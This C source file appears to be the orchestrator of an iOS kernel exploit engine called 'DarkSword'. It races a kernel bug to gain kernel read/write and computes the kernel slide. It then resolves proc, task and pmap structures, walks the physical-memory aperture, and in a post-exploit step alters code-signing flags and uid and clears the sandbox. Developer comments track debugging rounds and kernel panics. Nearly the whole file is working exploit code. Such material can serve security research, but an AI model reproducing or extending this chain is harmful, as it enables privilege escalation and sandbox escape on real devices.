//
//  ds_api.c — the orchestrator: one entry point, one report, one log sink.
//
//  Simulator note: like ke_glue.c before it, the engine compiles everywhere but runs
//  nowhere — TARGET_OS_SIMULATOR builds get explicit refusals so the Swift layer
//  compiles unchanged and CI can still type-check the whole pipeline.
//

#include "ds_common.h"
#include "ds_offsets.h"
#include "ds_krw.h"
#include "ds_race.h"
#include "ds_chain.h"
#include "ds_physmap.h"
#include "ds_post.h"

#include <TargetConditionals.h>
#include <mach/mach_time.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdio.h>
#include <string.h>
#include <sys/sysctl.h>
#include <unistd.h>

// MARK: Log capture (every platform)

static _Atomic(void (*)(const char *)) g_log_callback = NULL;
static uint64_t g_last_kernel_base = 0;

void ds_log_set_callback(void (*callback)(const char *line)) {
    atomic_store(&g_log_callback, callback);
}

void ds_log_swift(const char *level, const char *message) {
    ds_log_emit(level, "%s", message);
}

void ds_log_emit(const char *level, const char *format, ...) {
    char buffer[1024];
    va_list args;
    va_start(args, format);
    vsnprintf(buffer, sizeof(buffer), format, args);
    va_end(args);

    fprintf(stderr, "[ds/%s] %s\n", level, buffer);

    void (*callback)(const char *) = atomic_load(&g_log_callback);
    if (callback) {
        char line[1100];
        snprintf(line, sizeof(line), "[ds/%s] %s", level, buffer);
        callback(line);
    }
}

// MARK: csops (raw syscall — the true kernel flags even if libc csops is hooked)

uint32_t ds_self_csflags(void) {
#ifndef SYS_csops
#define SYS_csops 169
#endif
    uint32_t flags = 0;
    if (syscall(SYS_csops, getpid(), 0 /* CS_OPS_STATUS */, &flags, sizeof(flags)) != 0) {
        return 0;
    }
    return flags;
}

static _Atomic(bool) g_run_in_progress = false;

#if TARGET_OS_SIMULATOR

int ds_run(ds_run_report *out) {
    if (out) {
        memset(out, 0, sizeof(*out));
        out->rc = DS_RC_SIMULATOR;
        snprintf(out->machine, sizeof(out->machine), "simulator");
    }
    DS_LOG_ERR("the DarkSword engine is device-only");
    return DS_RC_SIMULATOR;
}

bool ds_krw_live(void) { return false; }

#else  // device

int ds_run(ds_run_report *out) {
    bool expected = false;
    if (out) { memset(out, 0, sizeof(*out)); }
    if (!atomic_compare_exchange_strong(&g_run_in_progress, &expected, true)) {
        if (out) { out->rc = DS_RC_BUSY; }
        DS_LOG_ERR("ds_run: a run is already in progress");
        return DS_RC_BUSY;
    }

    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    const uint64_t started = mach_absolute_time();
    int rc = DS_RC_OK;

    ds_offsets_read_osbuild(out->osversion, sizeof(out->osversion));
    ds_offsets_read_machine(out->machine, sizeof(out->machine));

    // Round 57: state the build in the log FIRST. The three 2026-12-07 panics were
    // bit-exact reconstructions of the round-55 DRAM-window floor hole (leaf PAs
    // 31.46/31.53/31.60 GiB, all below gPhysBase) — but the 18:23 one came AFTER the
    // round-56 fix that refuses exactly those PAs, so which build actually ran had
    // become unverifiable. Every future DarkSwordLog now answers that question.
    DS_LOG("engine: DarkSword build round-62 — aperture-bias walk, proven geometry, walk telemetry");

    // Round 57: narrow the physmap DRAM window to the REAL aperture top. The aperture
    // maps [gPhysBase, gPhysBase + hw.memsize); on this 3 GiB A11 device that is
    // [0x800000000, 0x8C0000000) — PAs above 0x8C0000000 alias UNMAPPED and the old
    // 6 GiB default ceil admitted them for garbage descriptors.
    uint64_t memsize = 0;
    size_t memsize_len = sizeof(memsize);
    if (sysctlbyname("hw.memsize", &memsize, &memsize_len, NULL, 0) != 0 || memsize == 0) {
        memsize = 0xC0000000ULL;   // 3 GiB A11 fallback if the sysctl is unavailable
        DS_LOG_ERR("engine: hw.memsize unavailable — using the 3 GiB A11 default ceil");
    }
    ds_physmap_set_dram_window(0x800000000ULL, 0x800000000ULL + memsize);

    const ds_branch *branch = ds_offsets_select_branch();
    if (!branch) {
        rc = DS_RC_UNSUPPORTED;
        goto finish;
    }
    snprintf(out->chain_branch, sizeof(out->chain_branch), "%s", branch->name);

    // 1. Trigger: win the race, get kernel r/w + kernel base.
    uint64_t kernel_base = 0;
    if (ds_race_start(branch, &kernel_base) != 0) {
        rc = DS_RC_TRIGGER;
        goto finish;
    }
    out->kernel_base = kernel_base;
    out->kernel_slide = kernel_base - 0xfffffff007004000ULL;
    g_last_kernel_base = kernel_base;

    // Round 58: forbid the alias walk and every candidate scan from touching the
    // kernel image proper. The image contains unmapped segment-gap holes and no real
    // map, pmap, or root table ever lives inside it — all four 2026-12-07 panics
    // dereferenced a stale candidate that landed at image offsets +0x12C7000..0x12CC400.
    ds_physmap_set_image_window(kernel_base, kernel_base + 0x4000000ULL);

    if (!ds_krw_live_probe(kernel_base)) {
        DS_LOG_ERR("ds_run: the engine returned but the primitive does not answer");
        rc = DS_RC_KRW_DEAD;
        goto finish;
    }

    // 2. Verified chain: proc → proc_ro → task → pmap (+ aperture bias).
    ds_chain_result chain;
    rc = ds_chain_resolve(branch, kernel_base, &chain);
    out->self_proc = chain.self_proc;
    out->self_proc_ro = chain.self_proc_ro;
    out->self_task = chain.self_task;
    out->self_pmap = chain.self_pmap;
    out->kernel_pmap = chain.kernel_pmap;
    if (rc != DS_RC_OK) { goto finish; }

    // 3. Aperture: geometry decided by zero-read invariants; bias + root from the
    //    kernel pmap that ALREADY passed a full alias proof in ds_chain_resolve.
    ds_physmap pm;
    memset(&pm, 0, sizeof(pm));
    pm.root_va = chain.kernel_pmap_root;
    pm.bias = chain.bias;
    pm.proven = false;

    {
        const ds_geometry *candidates[2] = { &ds_geometry_subpage_l1, &ds_geometry_full_l1 };
        // Round 62: use the geometry whose FULL alias proof passed in the chain — the
        // zero-read selector alone picks subPageL1 for the page-aligned kernel root,
        // which walks the wrong entries. And the verified root IS image-resident
        // (the static kernel_pmap): allow_image_root must ride along or every
        // post-stage proof refuses at the round-58 image guard.
        const ds_geometry *geometry = NULL;
        if (chain.geometry[0] != '\0') {
            for (size_t gi = 0; gi < 2; gi++) {
                if (strcmp(chain.geometry, candidates[gi]->name) == 0) {
                    geometry = candidates[gi];
                    break;
                }
            }
        }
        if (!geometry) { geometry = ds_physmap_select_geometry(candidates, 2, pm.root_va); }
        if (!geometry) {
            rc = DS_RC_PHYSMAP;
            goto finish;
        }
        pm.geometry = geometry;
        pm.allow_image_root = true;
        pm.proven = true;
        snprintf(out->chain_branch + strlen(out->chain_branch),
                 sizeof(out->chain_branch) - strlen(out->chain_branch), "/%s", geometry->name);
        ds_physmap_crosscheck_lowglo(0, pm.bias, ds_kread64);   // evidence only
    }

    // 4. Post-exploit: csflags → uid → sandbox (probe-and-verify).
    ds_post_result post;
    rc = ds_post_apply(branch, &chain, &pm, &post);
    out->csflags_before = post.csflags_before;
    out->csflags_after = post.csflags_after;
    out->uid_after = post.uid_after;
    out->sandbox_cleared = post.sandbox_cleared;
    out->sandbox_slot = post.sandbox_slot;

finish:
    if (out) { out->rc = rc; }
    const uint64_t ended = mach_absolute_time();
    if (out) {
        out->elapsed_ms = (double)(ended - started) * timebase.numer / timebase.denom / 1e6;
    }
    DS_LOG("ds_run finished: rc=%d (%.1f ms)", rc, out ? out->elapsed_ms : 0.0);
    atomic_store(&g_run_in_progress, false);
    return rc;
}

bool ds_krw_live(void) {
    // Answers only when a run of THIS process left the primitive live; the probe
    // re-reads the kernel Mach-O header through the socket primitive.
    if (g_last_kernel_base == 0) { return false; }
    return ds_krw_live_probe(g_last_kernel_base);
}

#endif  // TARGET_OS_SIMULATOR
